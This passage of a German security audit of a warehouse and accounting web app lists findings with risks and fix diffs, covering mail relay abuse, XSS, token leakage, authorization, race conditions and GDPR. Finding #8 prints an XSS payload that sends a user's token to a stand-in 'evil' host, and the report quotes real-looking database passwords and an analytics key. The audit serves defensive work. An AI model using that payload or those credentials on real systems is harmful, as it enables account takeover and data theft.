+            continue  # jemand war schneller — nächstes Los, Rest wird gemeldet
+        # Nachlauf: Los leer → versendet, quantity_packed nicht negativ
+        await db.packing_items.update_one(
+            {"id": src["id"], "quantity_production": {"$lte": 0}},
+            {"$set": {"status": "versendet", "quantity_production": 0, "quantity_packed": 0}},
+        )
+        await db.packing_items.update_one(
+            {"id": src["id"], "quantity_packed": {"$lt": 0}}, {"$set": {"quantity_packed": 0}}
+        )
+        consumed_ids.append(src["id"])
+        remaining -= take
```

Für `pick-stock`: `picked_quantity` per `$inc` und Filter
`items.<n>.picked_quantity: {"$lte": open_before}` statt `$set` aus der gelesenen Kopie.
Alternativ MongoDB-Replica-Set mit einem Knoten aktivieren und echte Transaktionen
nutzen (motor unterstützt `start_session()`); das löst #14, #15, #32 gleich mit.

**Aufwand:** M (punktuell) / L (Transaktionen)

---

### #7 | hoch | Sicherheit (offenes Mail-Relay) | `backend/routes/warehouse.py:673-701`, `backend/services/email_service.py:372,502`, `backend/routes/sales.py:1827-1885`, `backend/routes/purchase.py:1806,2602`, `backend/routes/invoices.py:2020-2048`

**Problem:** `send-deviation-email` nimmt `to_email`, `subject` und `body` (roh als
HTML) aus einem `dict`, `order_id` ist optional. Die vier Beleg-Versender erlauben
freien `recipient_email` (String, kein `EmailStr`), `message` (ungeescapt ins HTML) und
`custom_attachment` mit beliebigem Dateinamen und Inhalt.

**Risiko:** Jeder Mitarbeiter verschickt beliebiges HTML mit beliebigem Anhang (auch
`.exe` als Base64) an beliebige Adressen mit der Firmen-Absenderadresse über das
Resend-Konto. Reputationsschaden der Domain, Phishing im Firmennamen.

**Fix:** Empfänger auf Adressen aus dem Kundenstamm/Lieferantenstamm des Belegs
beschränken (plus Mitarbeiter-Adressen), `EmailStr`, `html.escape` auf Freitext,
Anhang-Endungen und Größe wie in `utils/attachments.ALLOWED_EXTENSIONS`.

```diff
--- a/backend/routes/warehouse.py
+++ b/backend/routes/warehouse.py
+class DeviationEmail(BaseModel):
+    to_email: EmailStr
+    subject: str = Field(max_length=200)
+    body: str = Field(max_length=20000)
+    order_id: str
+    item_index: int
+
 @router.post("/warehouse/incoming/send-deviation-email")
-async def send_deviation_email(data: dict = Body(...), current_user: User = Depends(get_current_user)):
+async def send_deviation_email(data: DeviationEmail, current_user: User = Depends(get_current_user)):
     from services.email_service import email_service
-    to_email = data.get("to_email")
-    if not to_email:
-        raise HTTPException(status_code=400, detail="Keine E-Mail-Adresse angegeben")
-    subject = data.get("subject", "Produktionsabweichung")
-    body = data.get("body", "")
+    db = get_db()
+    order = await db.purchase_orders.find_one({"id": data.order_id})
+    if not order:
+        raise HTTPException(status_code=404, detail="Bestellung nicht gefunden")
+    allowed = await allowed_recipients_for_order(db, order)   # Kunde + Lieferant + Kontakte
+    if data.to_email.lower() not in allowed:
+        raise HTTPException(status_code=400, detail="Empfänger gehört nicht zum Beleg")
+    body = html.escape(data.body).replace("\n", "<br>")
```

**Umgesetzt** — Inhalt am 2026-09-09, Empfänger und Protokoll am 2026-09-10:

* **Freitext, Anhänge, Belegbezug** (`utils/mail_guard.py`): escaped, Endung und
  Größe wie bei den Kundendateien, Abweichungs-Mail nur noch zu einer echten
  Bestellposition.
* **Empfänger** (`routes/helpers/versand.py`): erlaubt sind die hinterlegten
  Adressen des Kunden bzw. Lieferanten **dieses** Belegs, weitere Adressen auf
  derselben Domain, Mitarbeiter und die Firma selbst. Freemail-Domains zählen
  exakt, aber öffnen nicht die Nachbarschaft. Ein Administrator darf darüber
  hinaus — der Versand steht dann als `frei` im Protokoll.
* **Protokoll** (`sent_emails`): wer wann welchen Beleg an welche Adresse
  geschickt hat, sichtbar am Beleg. Vorher gab es dazu **keine** Angabe im
  System.

Statt der vorgeschlagenen harten Positivliste die Domain-Regel: der Fall
„schicken Sie das auch an meinen Kollegen" ist Alltag, und eine Sperre, die
ihn erzwingt, wird über das private Mailprogramm umgangen — wo gar nichts mehr
nachvollziehbar ist.

**Aufwand:** M

---

### #8 | hoch | Datei-Upload / Stored XSS | `backend/routes/invoices.py:2223-2246`, `backend/routes/logistics.py:779-842`, `frontend/src/components/accounting/IncomingInvoicesTab.js:206-212`

**Problem:** Eingangsrechnungen und Frachtdokumente werden ohne Endungs-, Typ- oder
Größenprüfung gespeichert; `file_type` ist der vom Client gelieferte Content-Type. Das
Frontend öffnet die Datei als `blob:`-URL mit genau diesem Typ:

```js
const blob = new Blob([res.data], { type: inv.file_type || 'application/pdf' });
window.open(window.URL.createObjectURL(blob), '_blank');
```

`blob:`-URLs laufen im Origin der App.

**Risiko:** Mitarbeiter lädt `rechnung.html` mit
`<script>fetch('https://evil/?t='+localStorage.token)</script>` und Content-Type
`text/html` hoch. Jeder Kollege, der „Ansehen" klickt, sendet sein 24-h-JWT an den
Angreifer. Ohne Größenlimit füllt ein Upload zudem die Platte (Caddy erlaubt 100 MB je
Request, beliebig oft).

**Fix:** Endungs-Whitelist (`.pdf .png .jpg .jpeg .xml`), Größenlimit, MIME aus der
Endung ableiten statt aus dem Client, `Content-Disposition: attachment` beim Download,
und im Frontend nur PDFs inline anzeigen.

```diff
--- a/backend/routes/invoices.py
+++ b/backend/routes/invoices.py
+INCOMING_ALLOWED = {".pdf": "application/pdf", ".png": "image/png", ".jpg": "image/jpeg",
+                    ".jpeg": "image/jpeg", ".xml": "application/xml"}
+INCOMING_MAX_BYTES = 25 * 1024 * 1024
 ...
     invoice_id = str(uuid.uuid4())
-    ext = os.path.splitext(file.filename)[1]
+    ext = os.path.splitext(file.filename or "")[1].lower()
+    if ext not in INCOMING_ALLOWED:
+        raise HTTPException(status_code=422, detail=f"Dateityp {ext or '(ohne)'} nicht erlaubt")
     safe_name = f"{invoice_id}{ext}"
     file_path = os.path.join(INCOMING_INVOICE_DIR, safe_name)
     content = await file.read()
+    if len(content) > INCOMING_MAX_BYTES:
+        raise HTTPException(status_code=413, detail="Datei größer als 25 MB")
     with open(file_path, "wb") as f:
         f.write(content)
 ...
-        "file_type": file.content_type or "application/octet-stream",
+        "file_type": INCOMING_ALLOWED[ext],
```

```diff
--- a/frontend/src/components/accounting/IncomingInvoicesTab.js
+++ b/frontend/src/components/accounting/IncomingInvoicesTab.js
   const viewInvoice = async (inv) => {
+    if (inv.file_type !== 'application/pdf') return downloadInvoice(inv);
     try {
       const res = await apiClient.get(`/incoming-invoices/${inv.id}/download`, { responseType: 'blob' });
-      const blob = new Blob([res.data], { type: inv.file_type || 'application/pdf' });
+      const blob = new Blob([res.data], { type: 'application/pdf' });
```

Gleiches für `upload-document` / `upload-delivery-note` in `logistics.py`.

**Aufwand:** S

---

### #9 | hoch | Authentifizierung (Token-Leak) | `backend/routes/helpers/auth.py:47-57`, `frontend/src/utils/downloadFile.js:25-33`, `backend/Dockerfile:62`, `docker-compose.server.yml:81-85`

**Problem:** Das JWT wird als `?token=` an jede PDF- und Download-URL gehängt (16
Aufrufstellen). uvicorn läuft mit Access-Log (kein `--no-access-log`) und protokolliert
die Request-Zeile inklusive Query-String. Das Token ist 24 h gültig, nicht widerrufbar,
und steht außerdem in Browser-History und Tab-URL, weil PDFs `inline` geöffnet werden.

**Risiko:** `docker logs wawi_backend` enthält gültige Vollzugriffs-Tokens der letzten
Tage (5 × 10 MB Rotation). Jeder mit Zugriff auf die Docker-Logs, den Host oder ein
Log-Backup ist eingeloggt. Bei `SITE_ADDRESS=:80` reist das Token im Klartext.

**Fix:** Kurzlebige Download-Tokens (60 s, Zweck „download", kein Vollzugriff) plus
Access-Log ohne Query.

```diff
--- a/backend/routes/helpers/auth.py
+++ b/backend/routes/helpers/auth.py
+DOWNLOAD_TOKEN_SECONDS = 60
+
+def create_download_token(user_id: str, path: str) -> str:
+    return jwt.encode({"sub": user_id, "scope": "download", "path": path,
+                       "exp": datetime.now(timezone.utc) + timedelta(seconds=DOWNLOAD_TOKEN_SECONDS)},
+                      JWT_SECRET, algorithm=JWT_ALGORITHM)
 ...
-    elif token:
-        raw_token = token
+    elif token:
+        raw_token = token
+        query_scoped = True
     ...
     payload = jwt.decode(raw_token, JWT_SECRET, algorithms=[JWT_ALGORITHM])
+    if query_scoped and payload.get("scope") != "download":
+        raise HTTPException(status_code=401, detail="Header-Token darf nicht als Query verwendet werden")
+    if query_scoped and payload.get("path") != request.url.path:
+        raise HTTPException(status_code=401, detail="Download-Token gilt nicht für diesen Pfad")
```

Neuer Endpunkt `POST /auth/download-token` (`{"path": "/api/invoices/…/pdf"}`), den
`serverUrl()` im Frontend vor jedem `window.open` aufruft. Übergangsweise reicht auch
`{"scope":"download"}` ohne Pfadbindung.

```diff
--- a/backend/Dockerfile
+++ b/backend/Dockerfile
-CMD ["uvicorn", "server:app", "--host", "0.0.0.0", "--port", "8001", "--workers", "1"]
+CMD ["uvicorn", "server:app", "--host", "0.0.0.0", "--port", "8001", "--workers", "1", "--no-access-log"]
```

**Aufwand:** M

---

### #10 | hoch | Autorisierung (destruktive Endpunkte) | siehe Tabelle

**Problem:** Diese Endpunkte verlangen nur „eingeloggt":

| Endpunkt | Fundstelle |
|---|---|
| `DELETE /sales-quotes/{id}` | `backend/routes/sales.py:932` |
| `DELETE /order-confirmations/{id}` | `backend/routes/sales.py:1209` |
| `DELETE /packing-items/{id}` (Lagerbestand) | `backend/routes/logistics.py:282` |
| `DELETE /registered-freight/{id}`, `DELETE /delivery-notes/{id}` | `backend/routes/logistics.py:769,1024` |
| `DELETE /incoming-invoices/{id}` (löscht auch die Datei) | `backend/routes/invoices.py:2336` |
| `POST /invoices/{id}/storno`, `POST /credit-notes`, `PUT /credit-notes/{id}/settle` | `backend/routes/invoices.py:996,211,271` |
| `GET /datev/buchungsstapel` (setzt `datev_exported_at`) | `backend/routes/datev.py:317-345` |
| `DELETE /stock-articles/{id}`, `/customer-files/{id}`, `/production-plan/{id}`, `/note-templates/{id}`, `/email-attachments/{id}`, Kundenhistorie | `stock_articles.py:192`, `customer_files.py:239`, `settings.py:426,118,212`, `customers.py:266` |

Admin-geschützt sind dagegen: Nutzer, Kunden (+Bulk), Lieferanten, Artikel,
Rechnungen, Provisionspartner, Anfragen, Bestellungen, Templates, Muster (endgültig).

**Risiko:** Ein Mitarbeiter storniert bezahlte Rechnungen (SR-Nummer wird verbraucht),
löscht Angebote mit laufender Bestellung (#12) oder Lagerbestand, und markiert Belege
als DATEV-exportiert, sodass sie nie im Stapel landen.

**Fix:** Mit der Dependency aus #3: `require_permission("can_delete_sales")`,
`require_permission("can_delete_accounting")`, `require_permission("can_edit_stock")`,
DATEV-Download `require_permission("can_edit_accounting")`. Zusätzlich Statusguards
(#12, #13).

**Aufwand:** S (sobald #3 da ist)

---

### #11 | hoch | Autorisierung (Konfiguration) | `backend/routes/settings.py:510-528` (Geschäftsregeln), `backend/routes/settings.py:451-463` (Produkteinstellungen), `backend/routes/settings.py:87-125` (Notiz-Templates), `backend/routes/settings.py:167-219` (E-Mail-Anlagen)

**Problem:** Nummernkreise, DATEV-Konten, Berater-/Mandantennummer, Materialdichten,
Gewichtsformeln, Klischee-Faktoren, E-Mail-Anlagen (z. B. „AGB.pdf") und
Notiz-Templates sind für jeden Mitarbeiter änderbar. `PUT /email-attachments/{id}`
prüft nur die Endung `.pdf` (Z. 195), nicht den Inhalt.

**Risiko:** Austausch der AGB-PDF, die ab dann mit jedem Angebot und jeder Rechnung an
Kunden geht; falsche Erlöskonten im DATEV-Stapel; Präfix-Manipulation (siehe #28);
Formel-DoS (#29).

**Fix:**

```diff
--- a/backend/routes/settings.py
+++ b/backend/routes/settings.py
 @router.put("/settings/business-rules")
-async def update_business_rules(rules: dict, current_user: User = Depends(get_current_user)):
+async def update_business_rules(rules: BusinessRulesUpdate, current_user: User = Depends(require_admin)):
```

`BusinessRulesUpdate` als Pydantic-Modell mit den bekannten Blöcken
(`price_calc`, `weight`, `purchase`, `transport`, `units`, `number_sequences`, `datev`);
für die Nummernkreise `prefix: constr(pattern=r"^[A-Z]{1,6}$")`. E-Mail-Anlagen und
Notiz-Templates: `require_permission("can_edit_settings")`.

**Aufwand:** M

---

### #12 | hoch | Korrektheit (Status-Automat Verkauf) | `backend/routes/sales.py:944-982` (approve), `backend/routes/sales.py:1917` (convert-to-purchase-order), `backend/routes/sales.py:912-939` (PUT/DELETE)

**Problem:** `approve` prüft nur `merged_into` und setzt bedingungslos
`status="approved"`. `convert-to-purchase-order` akzeptiert `ordered` und prüft nicht,
ob es zum Angebot schon Bestellungen gibt (anders als `convert-to-confirmation`,
Z. 1492-1499). Angebote sind nach Freigabe und Bestellung frei editier- und löschbar.

**Risiko:** Angebot ist `ordered` → erneutes „Freigeben" setzt es auf `approved` zurück
→ zweite Bestellung mit neuer BEST-Nummer für dieselben Positionen → beim Wareneingang
doppelte Packing-Items. Gelöschtes Angebot lässt `resolve_confirmation_items`,
`find_confirmation_for_order` und die Druckdaten-Kette ins Leere laufen.

**Fix:**

```diff
--- a/backend/routes/sales.py
+++ b/backend/routes/sales.py
     if quote.get("merged_into"):
         raise HTTPException(...)
+    if quote.get("status") in ("ordered", "confirmed", "cancelled"):
+        raise HTTPException(status_code=409, detail=f"Angebot im Status '{quote['status']}' kann nicht erneut freigegeben werden")
 ...
 # convert-to-purchase-order
+    existing_orders = await db.purchase_orders.count_documents({"sales_quote_id": quote_id, "status": {"$ne": "cancelled"}})
+    if existing_orders:
+        raise HTTPException(status_code=409, detail="Zu diesem Angebot existieren bereits Bestellungen")
 ...
 # DELETE /sales-quotes/{id}
+    if quote.get("status") in ("approved", "ordered", "confirmed") or await db.purchase_orders.find_one({"sales_quote_id": quote_id}):
+        raise HTTPException(status_code=409, detail="Angebot hat Folgebelege und kann nicht gelöscht werden")
```

**Aufwand:** S

---

### #13 | hoch | Korrektheit (Status-Automat Rechnungen) | `backend/routes/invoices.py:177-204` (PUT/DELETE), `backend/routes/invoices.py:967-993` (Status), `backend/routes/invoices.py:996-1015` (Storno), `backend/routes/invoices.py:211-250` (Gutschrift), `backend/routes/invoices.py:1315-1368` (Vorkasse/Schlussrechnung)

**Problem:** Rechnungen sind nach `sent`, `paid` und nach `datev_exported_at`
editier- und löschbar; `PUT /status` erlaubt `paid → draft`. Storno prüft nicht
`paid` und nicht vorhandene Gutschriften; Gutschrift prüft nicht `storniert`; Vorkasse
setzt jede Rechnung auf `paid` und überschreibt `paid_amount`; die Schlussrechnung ist
beliebig oft anlegbar (`vorkasse_invoice_id` wird überschrieben).

**Risiko:** Bezahlte Rechnung → Storno **und** Gutschrift → Kunde doppelt
gutgeschrieben. Drei Schlussrechnungen zur selben Vorkasse. Exportierte Rechnung
nachträglich geändert → DATEV-Stapel und System weichen ab; der Doppelbuchungsschutz
(§5.7) sieht die Änderung nicht. Für die Buchhaltung (GoBD: Unveränderbarkeit) ist das
ein Compliance-Problem, kein reines Bug-Thema.

**Fix:** Einheitliche Guard-Funktion:

```diff
--- a/backend/routes/invoices.py
+++ b/backend/routes/invoices.py
+FINAL_STATES = {"paid", "storniert"}
+
+def assert_mutable(invoice: dict, action: str) -> None:
+    if invoice.get("datev_exported_at"):
+        raise HTTPException(409, f"{action}: Rechnung wurde bereits an DATEV exportiert")
+    if invoice.get("status") in FINAL_STATES:
+        raise HTTPException(409, f"{action}: Rechnung ist {invoice['status']}")
```

Aufrufe: in `update_invoice`, `delete_invoice`, `update_invoice_status` (zusätzlich
Übergangstabelle `draft→sent→paid`, kein Rückweg), `create_storno_invoice`
(zusätzlich `if await db.credit_notes.find_one({"invoice_id": invoice_id}): 409`),
`create_credit_note` (409 bei `storniert`/`is_storno`), Schlussrechnung (409 wenn
`vorkasse_invoice_id` bereits gesetzt).

**Aufwand:** M

---

### #14 | hoch | Korrektheit (Wareneingang) | `backend/routes/warehouse.py:352-370` (receive), `backend/routes/warehouse.py:386-514` (send-to-logistics)

**Problem:** Das komplette `items`-Array der Bestellung wird aus einer gelesenen Kopie
per `$set` überschrieben (kein Positional-Update). `send_to_logistics` prüft
`sent_to_logistics` nicht, schreibt das Flag **vor** dem Insert des Packing-Items
(Z. 422-426) und setzt bei bereits vorhandenem Item `quantity_production = net_qty`
absolut (Z. 511-514).

**Risiko:** Zwei Mitarbeiter erfassen gleichzeitig Ist-Mengen für Position 1 und 2
derselben Bestellung → der zweite Write löscht die Menge des ersten. Position 10.000,
davon 4.000 per Split ins Lager (Original 6.000) → erneuter „an Logistik" setzt das
Original auf 10.000 zurück → 14.000 im Umlauf. Das widerspricht direkt CLAUDE.md §5.5a.

**Fix:**

```diff
--- a/backend/routes/warehouse.py
+++ b/backend/routes/warehouse.py
-        items_list[item_index]["sent_to_logistics"] = True
-        await db.purchase_orders.update_one(
-            {"id": order_id},
-            {"$set": {"items": items_list, "updated_at": ...}}
-        )
+        if item.get("sent_to_logistics"):
+            results.append({"order_id": order_id, "error": "Position bereits an die Logistik gegeben"})
+            continue
         # … Packing-Item anlegen (bestehender Code) …
+        # Flag erst NACH erfolgreichem Insert, und nur das eine Feld:
+        await db.purchase_orders.update_one(
+            {"id": order_id},
+            {"$set": {f"items.{item_index}.sent_to_logistics": True, "updated_at": datetime.now(timezone.utc).isoformat()}}
+        )
```

Und in `receive_items`: `{"$set": {f"items.{idx}.received_quantity": qty, ...}}` statt
`items: items_list`. Der Zweig „Item existiert bereits" (Z. 511-514) darf die Menge nicht
mehr überschreiben, sondern nur melden.

**Aufwand:** S

---

### #15 | hoch | Korrektheit (Sammelbelege) | `backend/routes/sales.py:826-832`, `backend/routes/purchase.py:1076-1087`

**Problem:** Sammelbeleg wird eingefügt, danach die Quellen auf `merged` gesetzt; der
Update-Filter enthält weder Status noch `merged_into: null`.

**Risiko:** Zwei Nutzer kombinieren überlappende Angebote gleichzeitig → dieselben
Positionen in zwei Sammelbelegen, beide mit verbrauchter ANG- und PRJ-Nummer. Scheitert
der zweite Write, bleibt eine Quelle aktiv und der Sammelbeleg existiert trotzdem.

**Fix:** Erst die Quellen atomar reservieren, dann einfügen:

```diff
+    res = await db.sales_quotes.update_many(
+        {"id": {"$in": source_ids}, "status": {"$in": list(COMBINABLE_QUOTE_STATUS)}, "merged_into": None},
+        {"$set": {"status": "merged", "merged_into": new_id}})
+    if res.modified_count != len(source_ids):
+        # Rollback der bereits markierten
+        await db.sales_quotes.update_many({"merged_into": new_id}, {"$set": {"status": "draft"}, "$unset": {"merged_into": ""}})
+        raise HTTPException(409, "Mindestens ein Angebot wurde inzwischen verändert")
+    await db.sales_quotes.insert_one(combined)
```

**Aufwand:** S

---

### #16 | hoch | Korrektheit (stille Fehler beim Mailversand) | `backend/services/email_service.py:114-115`, `backend/routes/invoices.py:2085-2098`, `backend/routes/sales.py:1887-1898,2581-2592`, `backend/routes/purchase.py:1967-1978,2654-2665`, `frontend/src/components/accounting/OutgoingInvoicesTab.js:234-236`, `frontend/src/components/purchase/PurchaseOrderDetailPage.js:403`, `frontend/src/components/purchase/inquiry/PurchaseInquiryEmailModal.js:274`

**Problem:** Eine Resend-Exception wird zu `{"success": false, "error": …}` mit
HTTP 200. Kein Frontend-Aufrufer prüft `res.data.success`.

**Risiko:** Resend-Key fehlt oder Rate-Limit → Toast „Versendet", Modal schließt, der
Beleg bleibt `draft`. Der Nutzer glaubt, die Rechnung sei beim Kunden; Mahnfristen
laufen von einem Versand, der nie stattfand.

**Fix:** Im Backend 502 statt 200:

```diff
--- a/backend/routes/sales.py
+++ b/backend/routes/sales.py
     result = await email_service.send_quote_email(...)
-    if result.get("success"):
-        await db.sales_quotes.update_one(...)
-    return result
+    if not result.get("success"):
+        raise HTTPException(status_code=502, detail=f"E-Mail-Versand fehlgeschlagen: {result.get('error', 'unbekannt')}")
+    await db.sales_quotes.update_one(...)
+    return result
```

Gleiches in den anderen vier Versand-Routen. Das Frontend fängt dann über den
bestehenden `catch` und zeigt einen Fehler-Toast.

**Aufwand:** S

---

### #17 | hoch | Korrektheit (Beträge) | `backend/models/invoice.py:277-287`, `backend/routes/invoices.py:91-96,1085-1090,1110-1111,1237-1240,1380-1386,1142-1145,1167-1170,1249-1252`, `backend/services/pdf_service.py:948,1291,1412`, `backend/utils/pricing.py:108,125`

**Problem:** `Invoice.gross_total` und die inline-Berechnungen in payment-info, Skonto,
Schlussrechnung und Gutschrift-Verrechnung rechnen ohne Klischee, ohne Steuerfall
(`is_vat_free`), ungerundet und mit `tax_rate`-Default 19. PDF, ZUGFeRD-XML, Liste und
DATEV nutzen dagegen `utils/tax.document_totals`. Angebot/AB/Bestell-PDF und
`recalculate_totals` rechnen fest 19 %.

**Risiko:** Steuerfreier EU-Kunde, Netto 1.000 € + Klischee 200 €: PDF/XML/DATEV zeigen
1.200,00 €, `payment-info.gross_total` 1.190,00 € → `remaining_amount` falsch, Skonto
auf falscher Basis, Gutschrift verrechnet 19 % auf einer steuerfreien Position. Angebot
weist 19 % aus, die Rechnung 0 %.

**Fix:** Einzige Wahrheit ist `document_totals`; `Invoice.gross_total` darauf umstellen
und die Inline-Stellen ersetzen:

```diff
--- a/backend/models/invoice.py
+++ b/backend/models/invoice.py
     @property
     def gross_total(self) -> float:
-        return sum(item.gross_amount for item in self.items)
+        from utils.tax import document_totals
+        return document_totals(self.model_dump(), customer=None)["gross"]
```

(oder besser: Property entfernen und die Aufrufer auf einen Helfer
`invoice_totals(db, invoice)` umstellen, der den Kunden lädt). Für Angebot/AB
`recalculate_totals` den Steuerfall des Kunden übergeben.

**Aufwand:** M

---

### #18 | hoch | DSGVO (Löschkonzept) | `backend/routes/customers.py:179-210`, `backend/routes/suppliers.py:117-128`, `backend/routes/auth.py:142-156`, `backend/routes/invoices.py:722-733`

**Problem:** Jede Löschung ist `delete_one` auf genau eine Collection. Es bleiben:
`customer_name`, Adresse, `contact_person` auf allen Belegen; `customer_files` samt
Base64-Inhalt; `customer_history`; `packing_items.customer_name`; Provisionen mit
`partner_id`; Mitarbeiter-E-Mail in `audit_log`, `incoming_invoices.uploaded_by`,
`sample_movements.created_by_email`. Es gibt keine Anonymisierung (einziger Treffer
`anonymize` betrifft neutrale Lieferscheine).

**Risiko:** Umgekehrt zur Rechtslage: Der Stammsatz (löschbar) verschwindet, die Belege
(10 Jahre aufbewahrungspflichtig nach §257 HGB/§147 AO) behalten alle Klarnamen. Ein
Löschbegehren (Art. 17) ist technisch nicht erfüllbar, ein Auskunftsbegehren (Art. 15)
nur per Mongo-Handarbeit über ~25 Collections.

**Fix (Konzept, Umsetzung in Phase 3 nach Abstimmung):**

1. **Kunde/Lieferant löschen** wird zu **„sperren + pseudonymisieren"**: Stammsatz bleibt
   mit `is_active=false`, `deleted_at`; Personenfelder (`first_name`, `last_name`,
   `contacts[]`, `notes`, `email_*`, `phone`) werden durch Platzhalter ersetzt.
   Firmenname und Rechnungsadresse bleiben (Beleg-Pflichtangabe). `customer_history`
   und `customer_files` werden gelöscht.
2. **Belege** behalten Firmenname + Adresse, verlieren aber `contact_person`,
   `contacts` und Notizen mit Personenbezug (Update über alle Collections mit
   `customer_id`).
3. **Mitarbeiter löschen** → `is_active=false` + E-Mail/Name durch
   `gelöschter-nutzer-<id>` ersetzen; denormalisierte E-Mail-Felder (#35) auf die UUID
   umstellen, damit nur eine Stelle zu pseudonymisieren ist.
4. **Auskunft**: `GET /customers/{id}/export` liefert JSON mit Stammsatz, Kontakten,
   Historie, Dateiliste und Belegköpfen; analog `GET /users/{id}/export`.
5. Endpunkte `reset-database` um einen Schutz erweitern, der Rechnungen mit
   `datev_exported_at` oder Status `sent`/`paid` nicht löscht, solange nicht
   `confirm: "RESET-INCLUDING-INVOICES"`.

**Aufwand:** L

---

### #19 | hoch | DSGVO (Drittanbieter vor Einwilligung) | `frontend/public/index.html:85-151`, `frontend/src/App.css:2`

**Problem:** PostHog (`us.i.posthog.com`, Projekt-Key im HTML) lädt bei jedem
Seitenaufruf vor dem Login ein Script von einem US-Host, vergibt eine Besucher-ID und
sendet per Autocapture `$pageview` mit `$current_url` (z. B. `/customers/<uuid>`),
Klick-Elementtexte (können Kunden- und Kontaktnamen aus Tabellen enthalten), IP und
User-Agent. Google Fonts (`@import` Inter) überträgt die IP jedes Nutzers an Google
(LG München I, 3 O 17493/20). Es gibt kein Consent-Banner; ein `DatenschutzPage`
existiert, nennt aber nach Code-Lage keinen der beiden.

**Risiko:** Übermittlung personenbezogener Daten in ein Drittland ohne Rechtsgrundlage
und ohne Information; abmahnfähig. PostHog-Key öffentlich → Fremde können Events in
das Projekt schreiben.

**Fix:** PostHog komplett entfernen (Altlast), Inter lokal bündeln.

```diff
--- a/frontend/public/index.html
+++ b/frontend/public/index.html
-        <script>
-            !(function (t, e) { ... })(document, window.posthog || []);
-            posthog.init("phc_yJW1VjHGGwmCbbrtczfqqNxgBDbhlhOWcdzcIJEOTFE", {
-                api_host: "https://us.i.posthog.com",
-                person_profiles: "identified_only",
-            });
-        </script>
```

```diff
--- a/frontend/src/App.css
+++ b/frontend/src/App.css
-@import url('https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap');
+/* Inter lokal: yarn add @fontsource/inter, dann in index.js: import '@fontsource/inter/400.css'; … */
```

Zusätzlich PostHog-Projekt im PostHog-Konto löschen (falls es je eines gab) und den
Datenschutztext um Resend und Make.com als Auftragsverarbeiter ergänzen.

**Aufwand:** S

---

### #20 | hoch | Korrektheit (Kappung) | `backend/routes/customers.py:135`, `backend/routes/articles.py:121`

**Problem:** `limit(500)` mit `sort created_at desc`, keine Pagination, kein Hinweis.

**Risiko:** Ab dem 501. Kunden fehlen die **ältesten** in allen Auswahllisten (Angebot,
Anfrage, Lieferantenstamm) → für Altkunden ist kein Beleg mehr anlegbar; niemand sieht,
dass gekappt wurde. Ein Verpackungshändler mit einigen Jahren Historie erreicht das.

**Fix:** Serverseitige Suche (`?q=`) + Pagination (`?skip=&limit=`) oder für die
Dropdowns ein schlankes `GET /customers/lookup` mit nur `id`, `customer_number`,
`company`, ohne Limit. Übergangsweise `limit(500)` → `limit(5000)` plus Header
`X-Truncated: true`.

**Aufwand:** M

---

### #21 | hoch | Konfiguration (Dev-Stack) | `docker-compose.yml:10,13,41-48,76`, `mongodb/init/init-business-central.js:8-16`

**Problem:** Mongo auf `0.0.0.0:27017` mit `admin/business_central_2024`, Backend auf
`0.0.0.0:8001` mit `--reload` und offenem `/docs`, JWT-Secret
`your-production-jwt-secret-change-this`, zweiter DB-User `bc_user_password_2024` im
Init-Skript.

**Risiko:** Der Betreiber hat bestätigt, dass ein Dev-Stack unter öffentlicher Domain
läuft. Falls das dieses File ist: Datenbank und Token-Fälschung offen im Internet
(CLAUDE.md warnt bereits vor dem Verwechseln der Compose-Dateien).

**Fix:** Diff siehe #2; zusätzlich `ports: ["127.0.0.1:8001:8001"]` fürs Backend und
das Init-Skript-Passwort aus einer Variablen. Auf dem Server nur
`docker-compose.server.yml` verwenden; `docker-compose.prod.yml` löschen (verweist auf
nicht existierende Dateien).

**Aufwand:** S

---

### #22 | hoch | Autorisierung (Admin-Verwaltung) | `backend/routes/auth.py:105-156`, `frontend/src/components/settings/ProfilePage.js:24,47-50`

**Problem:** Ein Admin kann sich selbst auf `employee` setzen; `delete_user` schützt nur
`user_id == current_user.id`, nicht den letzten Admin. `ProfilePage` ruft
`PUT /users/{id}` (für Employees 403, Speichern ist kaputt) und „Passwort ändern" macht
gar nichts.

**Risiko:** Instanz ohne Admin, kein Weg zurück außer Direktzugriff auf die DB.

**Fix:**

```diff
--- a/backend/routes/auth.py
+++ b/backend/routes/auth.py
+async def _assert_not_last_admin(db, user_id: str) -> None:
+    target = await db.users.find_one({"id": user_id}, {"role": 1})
+    if target and target.get("role") == UserRole.ADMIN:
+        others = await db.users.count_documents({"role": UserRole.ADMIN, "id": {"$ne": user_id}, "is_active": {"$ne": False}})
+        if others == 0:
+            raise HTTPException(status_code=409, detail="Der letzte aktive Admin kann nicht entfernt werden")
 ...
     if user_update.role is not None:
+        if user_update.role != UserRole.ADMIN:
+            await _assert_not_last_admin(db, user_id)
         update_data["role"] = user_update.role
+    if user_update.is_active is False:
+        await _assert_not_last_admin(db, user_id)
 ...
 async def delete_user(...):
     if user_id == current_user.id: ...
+    await _assert_not_last_admin(db, user_id)
```

Plus `PATCH /users/me` für Vor-/Nachname ohne Admin-Gate und `change-password` aus #3.

**Aufwand:** S

---

### #23 | hoch | Authentifizierung (Brute Force) | `backend/routes/auth.py:28,62-72`, `backend/models/user.py:61,70`, `deploy/Caddyfile`

**Problem:** Kein Rate-Limit (weder im Backend noch in Caddy), kein Lockout, keine
Passwortregel. Timing-Orakel: bcrypt läuft nur bei existierender E-Mail (~250 ms vs.
~1 ms). Registrierung meldet „Email already registered".

**Risiko:** Passwörter wie `a` sind erlaubt; Online-Brute-Force gegen bekannte
Mitarbeiter-Adressen ist unbegrenzt möglich.

**Fix:** `slowapi` (5 Versuche/Minute/IP auf `/auth/login`), Dummy-Hash bei unbekannter
E-Mail, Mindestlänge 12.

```diff
--- a/backend/routes/auth.py
+++ b/backend/routes/auth.py
+from slowapi import Limiter
+from slowapi.util import get_remote_address
+limiter = Limiter(key_func=get_remote_address)
+_DUMMY_HASH = hash_password("dummy-timing-equalizer")
 
 @router.post("/auth/login")
-async def login(user_data: UserLogin):
+@limiter.limit("5/minute")
+async def login(request: Request, user_data: UserLogin):
     db = get_db()
     user = await db.users.find_one({"email": user_data.email})
-    if not user or not verify_password(user_data.password, user["password_hash"]):
+    ok = verify_password(user_data.password, user["password_hash"] if user else _DUMMY_HASH)
+    if not user or not ok or user.get("is_active") is False:
         raise HTTPException(status_code=401, detail="Invalid credentials")
```

Caddy hinter einem Proxy: `X-Forwarded-For` beachten (`get_remote_address` liest
`request.client`; hinter Caddy uvicorn mit `--proxy-headers --forwarded-allow-ips=*`
starten, sonst limitiert man Caddys interne IP).

**Aufwand:** S

---

